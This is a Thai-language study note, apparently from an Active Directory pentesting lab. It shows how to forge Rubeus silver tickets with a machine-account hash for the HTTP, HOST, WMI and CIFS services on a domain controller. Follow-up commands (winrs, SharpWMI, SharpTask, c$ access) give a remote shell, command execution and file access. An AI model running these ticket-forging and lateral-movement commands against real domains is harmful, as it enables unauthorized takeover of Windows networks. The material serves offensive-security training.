### ก่อนอื่น — command มันเหมือนกันทุก service

เปลี่ยนแค่ `/service:` อย่างเดียว ที่เหลือเหมือนกันหมด:

```powershell
Rubeus.exe evasive-silver
  /service:[ชื่อ service]/[FQDN ของเครื่องเป้าหมาย]
  /rc4:[machine account hash]
  /sid:[domain SID]
  /ldap
  /user:Administrator
  /domain:dollarcorp.moneycorp.local
  /ptt
```

---

### แต่ละ service ทำอะไรได้ และใช้ tool อะไรต่อ

**HTTP** — เข้าได้ผ่าน WinRM (Windows Remote Management)

```powershell
/service:http/dcorp-dc.dollarcorp.moneycorp.local
```

ใช้ต่อด้วย `winrs` เพื่อได้ shell ทันที:

```powershell
winrs -r:dcorp-dc.dollarcorp.moneycorp.local cmd
```

---

**HOST** — เข้าถึง Scheduled Tasks บนเครื่องนั้น

```powershell
/service:host/dcorp-dc.dollarcorp.moneycorp.local
```

ใช้ต่อด้วย `sa-schtasksenum` ดู task หรือ `SharpTask` เพื่อสร้าง task รัน command ได้

---

**WMI** — รัน command จากระยะไกลได้เลย แต่ต้องทำ **2 ticket พร้อมกัน**

```powershell
/service:host/dcorp-dc.dollarcorp.moneycorp.local   ← ticket 1
/service:rpcss/dcorp-dc.dollarcorp.moneycorp.local  ← ticket 2
```

ขาดอันใดอันหนึ่งไม่ได้ครับ ใช้ต่อด้วย `SharpWMI`:

```powershell
SharpWMI.exe action=exec computername=dcorp-dc command="cmd.exe /c whoami"
```

---

**CIFS** — เข้าถึง File Share อ่าน/เขียนไฟล์บนเครื่องนั้น

```powershell
/service:cifs/dcorp-dc.dollarcorp.moneycorp.local
```

ใช้ต่อด้วย `dir` หรือ `copy` ปกติเลย:

```powershell
dir \\dcorp-dc\c$
```

---

### สรุปรวมให้เห็นภาพ

|Service|ticket กี่อัน|ทำได้|tool ที่ใช้ต่อ|
|---|---|---|---|
|**HTTP**|1|ได้ shell ผ่าน WinRM|`winrs`|
|**HOST**|1|จัดการ Scheduled Tasks|`sa-schtasksenum`, `SharpTask`|
|**WMI**|2 (HOST + RPCSS)|รัน command ได้เลย|`SharpWMI`|
|**CIFS**|1|อ่าน/เขียนไฟล์|`dir`, `copy`|

---

### Bonus: จะรู้ได้ยังไงว่าต้องใช้ hash ของใคร?

ง่ายมากครับ — ถามตัวเองแค่อย่างเดียว:

> **"service นี้รันด้วย account อะไร?"**

ถ้า service รันด้วย **Machine Account** (เช่น dcorp-dc$) → ใช้ Machine Account Hash

ถ้า service รันด้วย **User Account** (เช่น svcadmin) → ใช้ hash ของ user นั้น

ใน Lab นี้ทุก service บน dcorp-dc ใช้ **Machine Account Hash** ของ `dcorp-dc$` ทั้งหมดเลยครับ